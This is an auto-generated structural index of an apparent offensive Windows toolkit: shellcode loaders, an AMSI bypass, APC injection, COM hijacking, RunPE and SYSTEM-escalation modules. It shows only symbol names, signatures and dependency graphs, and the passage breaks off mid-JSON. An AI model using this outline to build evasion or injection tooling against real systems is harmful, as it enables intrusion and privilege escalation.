# Polyglot Codebase Knowledge Graph

> Generated offline by **readmenator**. 8 files, 297 symbols, 18 imports. Supports C, C++, Python, Go, Rust, JS/TS, Java, C#, Shell, PHP, Dart, GDScript, Nim, ASM, Ruby, Swift, Kotlin, Scala, Lua, Elixir.
> No LLMs. No tokens. Pure static analysis. See more [here](https://github.com/grisuno/ReadMenator)

**Start here:** Statistics Dashboard for scope, God Nodes for blast radius, Architecture Reference for per-file API. Agents: prefer `readmenator-agent/INDEX.md` + `SYMBOLS.md`.

**Total Files Parsed:** 8 | **Total Symbols Extracted:** 297 | **Total Imports:** 18
 | **Resolved Imports:** 5

<!-- ranking_model: v1.0 | weights: {ppr:0.45,auth:0.2,test:0.15,doc:0.1,fresh:0.1} | alpha:0.85 | commit:b3ca3bb | date:2026-07-18 -->


## Table of Contents

1. [Statistics Dashboard](#statistics-dashboard)
2. [Architectural Layers](#architectural-layers)
3. [Ranked Context](#ranked-context)
4. [God Nodes](#god-nodes)
5. [Community Analysis](#community-analysis)
6. [Suggested Questions](#suggested-questions)
7. [Hotspot Analysis](#hotspot-analysis)
8. [Change Impact Analysis](#change-impact-analysis)
9. [Suggested Linting Rules](#suggested-linting-rules)
10. [Orphans](#orphans)
11. [Query Recipes](#query-recipes)
12. [Structural Knowledge Map](#structural-knowledge-map)
13. [UML Class Diagram](#uml-class-diagram)
14. [Code Property Graph](#code-property-graph)
15. [Architecture Reference](#architecture-reference)
    - [C (6 files)](#c-6-files)
    - [H (1 files)](#h-1-files)
    - [SH (1 files)](#sh-1-files)

---

## Statistics Dashboard

| Metric | Value |
|--------|-------|
| Total Files | 8 |
| Total Symbols | 297 |
| Total Imports | 18 |
| Call Edges | 0 |
| Inheritance Edges | 0 |
| Languages | 3 |
| Avg Symbols/File | 37.1 |
| Avg Imports/File | 2.2 |
| Resolved Imports | 5 |

### Top Files by Import Count (Fan-Out)

| File | Imports | Symbols | Language |
|------|---------|---------|----------|
| `loader2.c` | 7 | 35 | c |
| `getsystem.c` | 2 | 17 | c |
| `loader.c` | 2 | 71 | c |
| `loader_fluc.c` | 2 | 94 | c |
| `shellcodeloader.c` | 2 | 47 | c |
| `sudo.c` | 2 | 29 | c |
| `beacon.h` | 1 | 4 | h |

### Top Files by Imported-By Count (Fan-In)

| File | Imported By | Symbols | Language |
|------|-------------|---------|----------|
| `beacon.h` | 5 | 4 | h |

---

## Architectural Layers

Auto-detected from path patterns, naming conventions, and imported frameworks.

| Layer | Files |
|-------|-------|
| utility | 7 |
| presentation | 1 |

### utility

- `beacon.h` (h, 4 symbols)
- `getsystem.c` (c, 17 symbols)
- `loader.c` (c, 71 symbols)
- `loader2.c` (c, 35 symbols)
- `loader_fluc.c` (c, 94 symbols)
- `shellcodeloader.c` (c, 47 symbols)
- `sudo.c` (c, 29 symbols)

### presentation

- `build.sh` (sh, 0 symbols)

---

## Ranked Context

Files ranked by composite score for the current query context. The ranking combines Personalized PageRank (query relevance), global authority, test coverage, documentation coverage, and code freshness. Model: v1.0.

| Rank | File | Composite | PPR | Authority | Test | Doc |
|------|------|-----------|-----|-----------|------|-----|
| 1 | `beacon.h` | 0.3579 | 0.5122 | 0.5122 | 0.00 | 0.25 |
| 2 | `shellcodeloader.c` | 0.0911 | 0.0976 | 0.0976 | 0.00 | 0.28 |
| 3 | `getsystem.c` | 0.0811 | 0.0976 | 0.0976 | 0.00 | 0.18 |
| 4 | `sudo.c` | 0.0807 | 0.0976 | 0.0976 | 0.00 | 0.17 |
| 5 | `loader.c` | 0.0803 | 0.0976 | 0.0976 | 0.00 | 0.17 |
| 6 | `loader_fluc.c` | 0.0762 | 0.0976 | 0.0976 | 0.00 | 0.13 |
| 7 | `loader2.c` | 0.0286 | 0.0000 | 0.0000 | 0.00 | 0.29 |
| 8 | `build.sh` | 0.0000 | 0.0000 | 0.0000 | 0.00 | 0.00 |

---

## God Nodes

Most architecturally central files ranked by combined import/export degree and symbol richness.

| File | Score | Connections | PageRank |
|------|-------|-------------|----------|
| `loader_fluc.c` | 11.4 | | 0.0976 |
| `beacon.h` | 10.4 | | 0.5122 |
| `loader.c` | 9.1 | | 0.0976 |
| `shellcodeloader.c` | 6.7 | | 0.0976 |
| `sudo.c` | 4.9 | | 0.0976 |
| `getsystem.c` | 3.7 | | 0.0976 |
| `loader2.c` | 3.5 | | 0.0000 |
| `build.sh` | 0.0 | | 0.0000 |

---

## Community Analysis

Files grouped by import-based community detection. Cohesion measures how tightly connected each community is internally.

### root (Cohesion: 1.00)

**6 files** in this community:

- `beacon.h` (h, 4 symbols)
- `getsystem.c` (c, 17 symbols)
- `loader.c` (c, 71 symbols)
- `loader_fluc.c` (c, 94 symbols)
- `shellcodeloader.c` (c, 47 symbols)
- `sudo.c` (c, 29 symbols)

---

## Suggested Questions

Auto-generated exploration prompts based on graph structure:

- What does loader_fluc.c depend on, and what depends on it? (1 connections)
- What does beacon.h depend on, and what depends on it? (5 connections)
- What does loader.c depend on, and what depends on it? (1 connections)
- How are the 6 files in 'root' related to each other?
- What is datap in beacon.h and how is it used?

---

## Hotspot Analysis

Files ranked by combined complexity (symbol count) and centrality (connection count). High-scoring files are architecturally critical and may need refactoring attention.

| File | Complexity | Centrality | Combined | Symbols | Connections |
|------|-----------|------------|----------|---------|-------------|
| `beacon.h` | 0.043 | 1.000 | 0.617 | 4 | 11 |
| `shellcodeloader.c` | 0.500 | 0.273 | 0.364 | 47 | 3 |
| `getsystem.c` | 0.181 | 0.273 | 0.236 | 17 | 3 |
| `sudo.c` | 0.308 | 0.273 | 0.287 | 29 | 3 |
| `loader.c` | 0.755 | 0.273 | 0.466 | 71 | 3 |
| `loader_fluc.c` | 1.000 | 0.273 | 0.564 | 94 | 3 |
| `loader2.c` | 0.372 | 0.636 | 0.531 | 35 | 7 |
| `build.sh` | 0.000 | 0.000 | 0.000 | 0 | 0 |

---

## Change Impact Analysis

Files sorted by how many other files would be affected if they changed. High-impact files should be changed with caution.

| File | Direct Dependents | Transitive Dependents | Total Impact |
|------|------------------|----------------------|--------------|
| `beacon.h` | 5 | 0 | 5 |
| `build.sh` | 0 | 0 | 0 |
| `getsystem.c` | 0 | 0 | 0 |
| `loader.c` | 0 | 0 | 0 |
| `loader2.c` | 0 | 0 | 0 |
| `loader_fluc.c` | 0 | 0 | 0 |
| `shellcodeloader.c` | 0 | 0 | 0 |
| `sudo.c` | 0 | 0 | 0 |

---

## Suggested Linting Rules

Automatically suggested linting and security rules based on patterns detected in the codebase. These can be exported as Semgrep rules using the `--export-rules` flag.

| Rule ID | Severity | Description | Language | Matches |
|---------|----------|-------------|----------|---------|
| `RM001` | info | Large number of functions in c: 141 total | c | 141 |

---

## Orphans

Files with no documentation or low connectivity. These are candidates for documentation investment or cleanup.

- `build.sh` (0 symbols, no doc)

---

## Query Recipes

Example queries you can run against this knowledge base using the ranking engine:

```
# Find files most relevant to a concept
readmenator query "Where is the import resolver implemented?"

# Rank files by relevance to a topic
readmenator query "How does documentation generation work?"

# Explain why a file ranks highly
readmenator query "explain readmenator/_documentation.py"

# Trace dependency paths with ranked context
readmenator query "path from CLI to exporter"
```

The ranking model uses the following signals:

- **Personalized PageRank** (45% weight): query-specific relevance via seed propagation
- **Global Authority** (20% weight): structural importance via standard PageRank
- **Test Coverage** (15% weight): fraction of symbols referenced in test files
- **Doc Coverage** (10% weight): presence of docstrings and file-level docs
- **Freshness** (10% weight): recent modification activity

Results include score decomposition and justification paths for each ranked item.

---

## Structural Knowledge Map

```mermaid
graph TD
    classDef mod fill:#1e1e1e,stroke:#ff6666,stroke-width:2px,color:#fff;
    classDef cls fill:#2d2d2d,stroke:#4ec9b0,stroke-width:2px,color:#fff;
    classDef fn fill:#333,stroke:#dcdcaa,stroke-width:1px,color:#dcdcaa;
    classDef ext fill:#111,stroke:#666,stroke-dasharray:5 5,color:#aaa;
    loader2_c["loader2.c (c)"]
    class loader2_c mod;
    loader2_c_IsMemoryReadableSafe["IsMemoryReadableSafe"]
    class loader2_c_IsMemoryReadableSafe fn;
    loader2_c --> loader2_c_IsMemoryReadableSafe
    loader2_c_CorrectedAPCBasedInjection["CorrectedAPCBasedInjection"]
    class loader2_c_CorrectedAPCBasedInjection fn;
    loader2_c --> loader2_c_CorrectedAPCBasedInjection
    loader2_c_FunctionalCOMHijack["FunctionalCOMHijack"]
    class loader2_c_FunctionalCOMHijack fn;
    loader2_c --> loader2_c_FunctionalCOMHijack
    loader2_c_EnhancedVectoredExceptionHandler["EnhancedVectoredExceptionHandler"]
    class loader2_c_EnhancedVectoredExceptionHandler fn;
    loader2_c --> loader2_c_EnhancedVectoredExceptionHandler
    loader2_c_EnhancedAMSIBypass["EnhancedAMSIBypass"]
    class loader2_c_EnhancedAMSIBypass fn;
    loader2_c --> loader2_c_EnhancedAMSIBypass
    subgraph community_0 ["root"]
    loader_fluc_c["loader_fluc.c (c)"]
    class loader_fluc_c mod;
    loader_c["loader.c (c)"]
    class loader_c mod;
    shellcodeloader_c["shellcodeloader.c (c)"]
    class shellcodeloader_c mod;
    sudo_c["sudo.c (c)"]
    class sudo_c mod;
    getsystem_c["getsystem.c (c)"]
    class getsystem_c mod;
    beacon_h["beacon.h (h)"]
    class beacon_h mod;
    build_sh["build.sh (sh)"]
    class build_sh mod;
    end
    getsystem_c -- resolved_imports --> beacon_h
    loader_c -- resolved_imports --> beacon_h
    loader_fluc_c -- resolved_imports --> beacon_h
    shellcodeloader_c -- resolved_imports --> beacon_h
    sudo_c -- resolved_imports --> beacon_h
    ext_windows_h["windows.h"]
    class ext_windows_h ext;
    beacon_h -.->|imports| ext_windows_h
    getsystem_c -.->|imports| ext_windows_h
    ext_beacon_h["beacon.h"]
    class ext_beacon_h ext;
    getsystem_c -.->|imports| ext_beacon_h
    loader_c -.->|imports| ext_windows_h
    loader_c -.->|imports| ext_beacon_h
    loader2_c -.->|imports| ext_windows_h
    ext_wininet_h["wininet.h"]
    class ext_wininet_h ext;
    loader2_c -.->|imports| ext_wininet_h
    ext_stdio_h["stdio.h"]
    class ext_stdio_h ext;
    loader2_c -.->|imports| ext_stdio_h
    ext_stdlib_h["stdlib.h"]
    class ext_stdlib_h ext;
    loader2_c -.->|imports| ext_stdlib_h
    ext_string_h["string.h"]
    class ext_string_h ext;
    loader2_c -.->|imports| ext_string_h
    ext_process_h["process.h"]
    class ext_process_h ext;
    loader2_c -.->|imports| ext_process_h
    ext_tlhelp32_h["tlhelp32.h"]
    class ext_tlhelp32_h ext;
    loader2_c -.->|imports| ext_tlhelp32_h
    loader_fluc_c -.->|imports| ext_windows_h
    loader_fluc_c -.->|imports| ext_beacon_h
    shellcodeloader_c -.->|imports| ext_windows_h
    shellcodeloader_c -.->|imports| ext_beacon_h
    sudo_c -.->|imports| ext_windows_h
    sudo_c -.->|imports| ext_beacon_h
```

---

## UML Class Diagram

Auto-generated Mermaid class diagram from parsed class-level symbols. Shows classes, structs, interfaces, traits, and their methods with inheritance and dependency relationships.

```mermaid
classDiagram
  class beacon_h_datap {
    <<struct>>
  }
  class getsystem_c_tagPROCESSENTRY32 {
    <<struct>>
    +my_stricmp(const char* s1, const char* s2)
    +go(char *args, int alen)
    +BeaconPrintf(CALLBACK_OUTPUT, "[GETSYSTEM][*] Iniciando escalada a SYSTEM...\n");
    +HANDLE(WINAPI *pCreateToolhelp32Snapshot_t)(DWORD, DWORD);
    +BOOL(WINAPI *pProcess32First_t)(HANDLE, LPPROCESSENTRY32);
    +PUCHAR(WINAPI *pGetSidSubAuthorityCount_t)(PSID);
    +LPVOID(WINAPI *pVirtualAlloc_t)(LPVOID, SIZE_T, DWORD, DWORD);
    +pCloseHandle(hSnap);
    +pGetTokenInformation(hPrimaryToken, TokenUser, NULL, 0, &dwSize);
    +pVirtualFree(pBuf, 0, MEM_RELEASE);
  }
  class loader_c__BASE_RELOCATION_ENTRY {
    <<struct>>
    +my_stricmp(const char *s1, const char *s2)
    +my_memcpy(void* dst, const void* src, size_t len)
    +my_strcpy(char* dst, const char* src)
    +my_atoi(const char* str)
    +ParseArgs(const char* args, int alen,
                      char* host, int* port, ch...
    +hookGetCommandLineW()
    +hookGetCommandLineA()
    +hook__p___argv(void)
    +hook__p___wargv(void)
    +hook__p___argc(void)
  }
  class loader_c__MODULEINFO {
    <<struct>>
    +my_stricmp(const char *s1, const char *s2)
    +my_memcpy(void* dst, const void* src, size_t len)
    +my_strcpy(char* dst, const char* src)
    +my_atoi(const char* str)
    +ParseArgs(const char* args, int alen,
                      char* host, int* port, ch...
    +hookGetCommandLineW()
    +hookGetCommandLineA()
    +hook__p___argv(void)
    +hook__p___wargv(void)
    +hook__p___argc(void)
  }
  class loader_c_DATA {
    <<struct>>
    +my_stricmp(const char *s1, const char *s2)
    +my_memcpy(void* dst, const void* src, size_t len)
    +my_strcpy(char* dst, const char* src)
    +my_atoi(const char* str)
    +ParseArgs(const char* args, int alen,
                      char* host, int* port, ch...
    +hookGetCommandLineW()
    +hookGetCommandLineA()
    +hook__p___argv(void)
    +hook__p___wargv(void)
    +hook__p___argc(void)
  }
  class loader_fluc_c__MODULEINFO {
    <<struct>>
    +my_memcpy(void* d, const void* s, SIZE_T n)
    +my_stricmp(const char* a, const char* b)
    +VEH(PEXCEPTION_POINTERS p)
    +InstallHook(BYTE* target, LPVOID hook, BYTE* backup)
    +RemoveHook(BYTE* target, BYTE* backup)
    +HookedSleep(DWORD ms)
    +GetNTHeaders(char* pe_buffer)
    +GetPEDirectory(PVOID pe_buffer, size_t dir_id)
    +RepairIAT(PVOID modulePtr)
    +RunPE(LPVOID lpParameter)
  }
  class loader_fluc_c_DATA {
    <<struct>>
    +my_memcpy(void* d, const void* s, SIZE_T n)
    +my_stricmp(const char* a, const char* b)
    +VEH(PEXCEPTION_POINTERS p)
    +InstallHook(BYTE* target, LPVOID hook, BYTE* backup)
    +RemoveHook(BYTE* target, BYTE* backup)
    +HookedSleep(DWORD ms)
    +GetNTHeaders(char* pe_buffer)
    +GetPEDirectory(PVOID pe_buffer, size_t dir_id)
    +RepairIAT(PVOID modulePtr)
    +RunPE(LPVOID lpParameter)
  }
  class loader_fluc_c_SLEEP_HOOK {
    <<struct>>
    +my_memcpy(void* d, const void* s, SIZE_T n)
    +my_stricmp(const char* a, const char* b)
    +VEH(PEXCEPTION_POINTERS p)
    +InstallHook(BYTE* target, LPVOID hook, BYTE* backup)
    +RemoveHook(BYTE* target, BYTE* backup)
    +HookedSleep(DWORD ms)
    +GetNTHeaders(char* pe_buffer)
    +GetPEDirectory(PVOID pe_buffer, size_t dir_id)
    +RepairIAT(PVOID modulePtr)
    +RunPE(LPVOID lpParameter)
  }
  class loader_fluc_c_FLUX_CTX {
    <<struct>>
    +my_memcpy(void* d, const void* s, SIZE_T n)
    +my_stricmp(const char* a, const char* b)
    +VEH(PEXCEPTION_POINTERS p)
    +InstallHook(BYTE* target, LPVOID hook, BYTE* backup)
    +RemoveHook(BYTE* target, BYTE* backup)
    +HookedSleep(DWORD ms)
    +GetNTHeaders(char* pe_buffer)
    +GetPEDirectory(PVOID pe_buffer, size_t dir_id)
    +RepairIAT(PVOID modulePtr)
    +RunPE(LPVOID lpParameter)
  }
  class shellcodeloader_c__CLIENT_ID {
    <<struct>>
    +my_memcpy(void* dst, const void* src, size_t len)
    +my_strlen(const char* str)
    +my_atoi(const char* str)
    +ParseArgs(const char* args, int alen,
                      DWORD* pid, char* dll, ch...
    +HashStringFowlerNollVoVariant1aA(LPCSTR String)
    +HashStringFowlerNollVoVariant1aW(LPCWSTR String)
    +_GetModuleHandle(ULONG dllHash)
    +_GetProcAddress(HMODULE dllBase, ULONG funcHash)
    +GetData(wchar_t* whost, DWORD port, wchar_t* wresource,
             LPVOID (WINAPI *pVirtua...
    +findMemoryHole(HANDLE proc, UINT_PTR exportAddr, SIZE_T size)
  }
  class shellcodeloader_c__UNICODE_STRING {
    <<struct>>
    +my_memcpy(void* dst, const void* src, size_t len)
    +my_strlen(const char* str)
    +my_atoi(const char* str)
    +ParseArgs(const char* args, int alen,
                      DWORD* pid, char* dll, ch...
    +HashStringFowlerNollVoVariant1aA(LPCSTR String)
    +HashStringFowlerNollVoVariant1aW(LPCWSTR String)
    +_GetModuleHandle(ULONG dllHash)
    +_GetProcAddress(HMODULE dllBase, ULONG funcHash)
    +GetData(wchar_t* whost, DWORD port, wchar_t* wresource,
             LPVOID (WINAPI *pVirtua...
    +findMemoryHole(HANDLE proc, UINT_PTR exportAddr, SIZE_T size)
  }
  class shellcodeloader_c__OBJECT_ATTRIBUTES {
    <<struct>>
    +my_memcpy(void* dst, const void* src, size_t len)
    +my_strlen(const char* str)
    +my_atoi(const char* str)
    +ParseArgs(const char* args, int alen,
                      DWORD* pid, char* dll, ch...
    +HashStringFowlerNollVoVariant1aA(LPCSTR String)
    +HashStringFowlerNollVoVariant1aW(LPCWSTR String)
    +_GetModuleHandle(ULONG dllHash)
    +_GetProcAddress(HMODULE dllBase, ULONG funcHash)
    +GetData(wchar_t* whost, DWORD port, wchar_t* wresource,
             LPVOID (WINAPI *pVirtua...
    +findMemoryHole(HANDLE proc, UINT_PTR exportAddr, SIZE_T size)
  }
  class shellcodeloader_c__PEB_LDR_DATA {
    <<struct>>
    +my_memcpy(void* dst, const void* src, size_t len)
    +my_strlen(const char* str)
    +my_atoi(const char* str)
    +ParseArgs(const char* args, int alen,
                      DWORD* pid, char* dll, ch...
    +HashStringFowlerNollVoVariant1aA(LPCSTR String)
    +HashStringFowlerNollVoVariant1aW(LPCWSTR String)
    +_GetModuleHandle(ULONG dllHash)
    +_GetProcAddress(HMODULE dllBase, ULONG funcHash)
    +GetData(wchar_t* whost, DWORD port, wchar_t* wresource,
             LPVOID (WINAPI *pVirtua...
    +findMemoryHole(HANDLE proc, UINT_PTR exportAddr, SIZE_T size)
  }
  class shellcodeloader_c__LDR_MODULE {
    <<struct>>
    +my_memcpy(void* dst, const void* src, size_t len)
    +my_strlen(const char* str)
    +my_atoi(const char* str)
    +ParseArgs(const char* args, int alen,
                      DWORD* pid, char* dll, ch...
    +HashStringFowlerNollVoVariant1aA(LPCSTR String)
    +HashStringFowlerNollVoVariant1aW(LPCWSTR String)
    +_GetModuleHandle(ULONG dllHash)
    +_GetProcAddress(HMODULE dllBase, ULONG funcHash)
    +GetData(wchar_t* whost, DWORD port, wchar_t* wresource,
             LPVOID (WINAPI *pVirtua...
    +findMemoryHole(HANDLE proc, UINT_PTR exportAddr, SIZE_T size)
  }
  class shellcodeloader_c__PEB {
    <<struct>>
    +my_memcpy(void* dst, const void* src, size_t len)
    +my_strlen(const char* str)
    +my_atoi(const char* str)
    +ParseArgs(const char* args, int alen,
                      DWORD* pid, char* dll, ch...
    +HashStringFowlerNollVoVariant1aA(LPCSTR String)
    +HashStringFowlerNollVoVariant1aW(LPCWSTR String)
    +_GetModuleHandle(ULONG dllHash)
    +_GetProcAddress(HMODULE dllBase, ULONG funcHash)
    +GetData(wchar_t* whost, DWORD port, wchar_t* wresource,
             LPVOID (WINAPI *pVirtua...
    +findMemoryHole(HANDLE proc, UINT_PTR exportAddr, SIZE_T size)
  }
  class shellcodeloader_c_DATA {
    <<struct>>
    +my_memcpy(void* dst, const void* src, size_t len)
    +my_strlen(const char* str)
    +my_atoi(const char* str)
    +ParseArgs(const char* args, int alen,
                      DWORD* pid, char* dll, ch...
    +HashStringFowlerNollVoVariant1aA(LPCSTR String)
    +HashStringFowlerNollVoVariant1aW(LPCWSTR String)
    +_GetModuleHandle(ULONG dllHash)
    +_GetProcAddress(HMODULE dllBase, ULONG funcHash)
    +GetData(wchar_t* whost, DWORD port, wchar_t* wresource,
             LPVOID (WINAPI *pVirtua...
    +findMemoryHole(HANDLE proc, UINT_PTR exportAddr, SIZE_T size)
  }
  class sudo_c_tagPROCESSENTRY32 {
    <<struct>>
    +my_stricmp(const char* s1, const char* s2)
    +go(char *args, int alen)
    +my_stricmp(const char* s1, const char* s2)
    +go(char *args, int alen)
    +BeaconPrintf(CALLBACK_OUTPUT, "[SUDO][*] Iniciando escalada a SYSTEM mediante impersonación...\n");
    +BOOL(WINAPI *pOpenProcessToken_t)(HANDLE, DWORD, PHANDLE);
    +PUCHAR(WINAPI *pGetSidSubAuthorityCount_t)(PSID);
    +pCloseHandle((HANDLE)hAdvapi32);
    +HANDLE(WINAPI *pCreateToolhelp32Snapshot_t)(DWORD, DWORD);
    +LPVOID(WINAPI *pVirtualAlloc_t)(LPVOID, SIZE_T, DWORD, DWORD);
  }
  class sudo_c_tagPROCESSENTRY32 {
    <<struct>>
    +my_stricmp(const char* s1, const char* s2)
    +go(char *args, int alen)
    +my_stricmp(const char* s1, const char* s2)
    +go(char *args, int alen)
    +BeaconPrintf(CALLBACK_OUTPUT, "[SUDO][*] Iniciando escalada a SYSTEM mediante impersonación...\n");
    +BOOL(WINAPI *pOpenProcessToken_t)(HANDLE, DWORD, PHANDLE);
    +PUCHAR(WINAPI *pGetSidSubAuthorityCount_t)(PSID);
    +pCloseHandle((HANDLE)hAdvapi32);
    +HANDLE(WINAPI *pCreateToolhelp32Snapshot_t)(DWORD, DWORD);
    +LPVOID(WINAPI *pVirtualAlloc_t)(LPVOID, SIZE_T, DWORD, DWORD);
  }
  getsystem_c_tagPROCESSENTRY32 --> beacon_h_datap : uses
  loader_c_DATA --> beacon_h_datap : uses
  loader_c__BASE_RELOCATION_ENTRY --> beacon_h_datap : uses
  loader_c__MODULEINFO --> beacon_h_datap : uses
  loader_fluc_c_DATA --> beacon_h_datap : uses
  loader_fluc_c_FLUX_CTX --> beacon_h_datap : uses
  loader_fluc_c_SLEEP_HOOK --> beacon_h_datap : uses
  loader_fluc_c__MODULEINFO --> beacon_h_datap : uses
  shellcodeloader_c_DATA --> beacon_h_datap : uses
  shellcodeloader_c__CLIENT_ID --> beacon_h_datap : uses
  shellcodeloader_c__LDR_MODULE --> beacon_h_datap : uses
  shellcodeloader_c__OBJECT_ATTRIBUTES --> beacon_h_datap : uses
  shellcodeloader_c__PEB --> beacon_h_datap : uses
  shellcodeloader_c__PEB_LDR_DATA --> beacon_h_datap : uses
  shellcodeloader_c__UNICODE_STRING --> beacon_h_datap : uses
  sudo_c_tagPROCESSENTRY32 --> beacon_h_datap : uses
```

---

## Code Property Graph

Machine-readable Code Property Graph (CPG) in JSON-LD format. This block allows AI agents to parse the full structural graph without additional file reads. Compatible with GraphRAG pipelines.

```json
{"@context": "https://schema.org", "analysis": {"communities": [{"cohesion": 1.0, "id": 0, "label": "root", "size": 6}], "god_nodes": [{"node_id": "loader_fluc.c", "score": 11.4}, {"node_id": "beacon.h", "score": 10.4}, {"node_id": "loader.c", "score": 9.1}, {"node_id": "shellcodeloader.c", "score": 6.7}, {"node_id": "sudo.c", "score": 4.9}, {"node_id": "getsystem.c", "score": 3.7}, {"node_id": "loader2.c", "score": 3.5}, {"node_id": "build.sh", "score": 0.0}], "surprising_connections": []}, "edges": [{"confidence": "EXTRACTED", "relation": "imports", "source": "beacon.h", "target": "windows.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "getsystem.c", "target": "windows.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "getsystem.c", "target": "beacon.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "loader.c", "target": "windows.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "loader.c", "target": "beacon.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "loader2.c", "target": "windows.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "loader2.c", "target": "wininet.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "loader2.c", "target": "stdio.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "loader2.c", "target": "stdlib.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "loader2.c", "target": "string.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "loader2.c", "target": "process.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "loader2.c", "target": "tlhelp32.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "loader_fluc.c", "target": "windows.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "loader_fluc.c", "target": "beacon.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "shellcodeloader.c", "target": "windows.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "shellcodeloader.c", "target": "beacon.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "sudo.c", "target": "windows.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "sudo.c", "target": "beacon.h"}, {"confidence": "EXTRACTED", "relation": "resolved_imports", "source": "getsystem.c", "target": "beacon.h"}, {"confidence": "EXTRACTED", "relation": "resolved_imports", "source": "loader.c", "target": "beacon.h"}, {"confidence": "EXTRACTED", "relation": "resolved_imports", "source": "loader_fluc.c", "target": "beacon.h"}, {"confidence": "EXTRACTED", "relation": "resolved_imports", "source": "shellcodeloader.c", "target": "beacon.h"}, {"confidence": "EXTRACTED", "relation": "resolved_imports", "source": "sudo.c", "target": "beacon.h"}], "generator": "readmenator", "metadata": {"edge_count": 23, "file_count": 8, "language_count": 3, "symbol_count": 297}, "nodes": [{"doc": "ifndef BEACON_H define BEACON_H  include <windows.h>", "id": "beacon.h", "kind": "module", "label": "beacon.h", "language": "h", "sha256": "62b2b09871fa2c14", "symbol_count": 4, "symbols": [{"kind": "struct", "line": 6, "name": "datap"}, {"kind": "macro", "line": 2, "name": "BEACON_H", "signature": "#define BEACON_H"}, {"kind": "macro", "line": 21, "name": "CALLBACK_OUTPUT", "signature": "#define CALLBACK_OUTPUT"}, {"kind": "macro", "line": 23, "name": "CALLBACK_ERROR", "signature": "#define CALLBACK_ERROR"}]}, {"id": "build.sh", "kind": "module", "label": "build.sh", "language": "sh", "sha256": "47b6c85d9381e8f2", "symbol_count": 0, "symbols": []}, {"id": "getsystem.c", "kind": "module", "label": "getsystem.c", "language": "c", "sha256": "b752019c88ea55a9", "symbol_count": 17, "symbols": [{"kind": "struct", "line": 31, "name": "tagPROCESSENTRY32"}, {"doc": "define TH32CS_SNAPPROCESS 0x00000002", "kind": "type_alias", "line": 30, "name": "dwSize", "signature": "typedef struct tagPROCESSENTRY32 { DWORD dwSize;"}, {"kind": "function", "line": 43, "name": "my_stricmp", "signature": "static int my_stricmp(const char* s1, const char* s2)"}, {"kind": "function", "line": 56, "name": "go", "signature": "void go(char *args, int alen)"}, {"kind": "function", "line": 58, "name": "BeaconPrintf", "signature": "BeaconPrintf(CALLBACK_OUTPUT, \"[GETSYSTEM][*] Iniciando escalada a SYSTEM...\\n\");"}, {"doc": "Resolver APIs de Toolhelp desde kernel32.dll", "kind": "function", "line": 78, "name": "HANDLE", "signature": "typedef HANDLE (WINAPI *pCreateToolhelp32Snapshot_t)(DWORD, DWORD);"}, {"kind": "function", "line": 79, "name": "BOOL", "signature": "typedef BOOL (WINAPI *pProcess32First_t)(HANDLE, LPPROCESSENTRY32);"}, {"kind": "function", "line": 85, "name": "PUCHAR", "signature": "typedef PUCHAR (WINAPI *pGetSidSubAuthorityCount_t)(PSID);"}, {"kind": "function", "line": 87, "name": "LPVOID", "signature": "typedef LPVOID (WINAPI *pVirtualAlloc_t)(LPVOID, SIZE_T, DWORD, DWORD);"}, {"kind": "function", "line": 130, "name": "pCloseHandle", "signature": "pCloseHandle(hSnap);"}, {"kind": "function", "line": 164, "name": "pGetTokenInformation", "signature": "pGetTokenInformation(hPrimaryToken, TokenUser, NULL, 0, &dwSize);"}, {"kind": "function", "line": 179, "name": "pVirtualFree", "signature": "pVirtualFree(pBuf, 0, MEM_RELEASE);"}, {"doc": "Solo símbolos que SÍ están en g_symbol_table estándar", "kind": "variable", "line": 25, "name": "__imp_LoadLibraryA", "signature": "extern PVOID __imp_LoadLibraryA;"}, {"kind": "variable", "line": 26, "name": "__imp_GetProcAddress", "signature": "extern PVOID __imp_GetProcAddress;"}, {"kind": "variable", "line": 27, "name": "__imp_CloseHandle", "signature": "extern PVOID __imp_CloseHandle;"}, {"kind": "macro", "line": 20, "name": "WIN32_LEAN_AND_MEAN", "signature": "#define WIN32_LEAN_AND_MEAN"}, {"kind": "macro", "line": 28, "name": "TH32CS_SNAPPROCESS", "signature": "#define TH32CS_SNAPPROCESS"}]}, {"id": "loader.c", "kind": "module", "label": "loader.c", "language": "c", "sha256": "3df7e53e6d02ed24", "symbol_count": 71, "symbols": [{"kind": "struct", "line": 40, "name": "_BASE_RELOCATION_ENTRY"}, {"kind": "struct", "line": 52, "name": "_MODULEINFO"}, {"doc": "================================ TIPOS MANUALES ================================", "kind": "struct", "line": 35, "name": "DATA"}, {"kind": "type_alias", "line": 39, "name": "12", "signature": "typedef struct _BASE_RELOCATION_ENTRY { WORD Offset : 12;"}, {"kind": "type_alias", "line": 44, "name": "NTSTATUS", "signature": "typedef LONG NTSTATUS;"}, {"doc": "define NtCurrentProcess() ((HANDLE)(LONG_PTR)-1)", "kind": "type_alias", "line": 51, "name": "lpBaseOfDll", "signature": "typedef struct _MODULEINFO { LPVOID lpBaseOfDll;"}, {"kind": "type_alias", "line": 57, "name": "HCRYPTPROV", "signature": "typedef ULONG_PTR HCRYPTPROV;"}, {"kind": "type_alias", "line": 59, "name": "HCRYPTHASH", "signature": "typedef ULONG_PTR HCRYPTHASH;"}, {"kind": "type_alias", "line": 60, "name": "HCRYPTKEY", "signature": "typedef ULONG_PTR HCRYPTKEY;"}, {"kind": "type_alias", "line": 61, "name": "HINTERNET", "signature": "typedef void* HINTERNET;"}, {"kind": "type_alias", "line": 62, "name": "ALG_ID", "signature": "typedef WORD ALG_ID;"}, {"kind": "type_alias", "line": 63, "name": "INTERNET_PORT", "signature": "typedef WORD INTERNET_PORT;"}, {"doc": "================================ FUNCIONES AUXILIARES 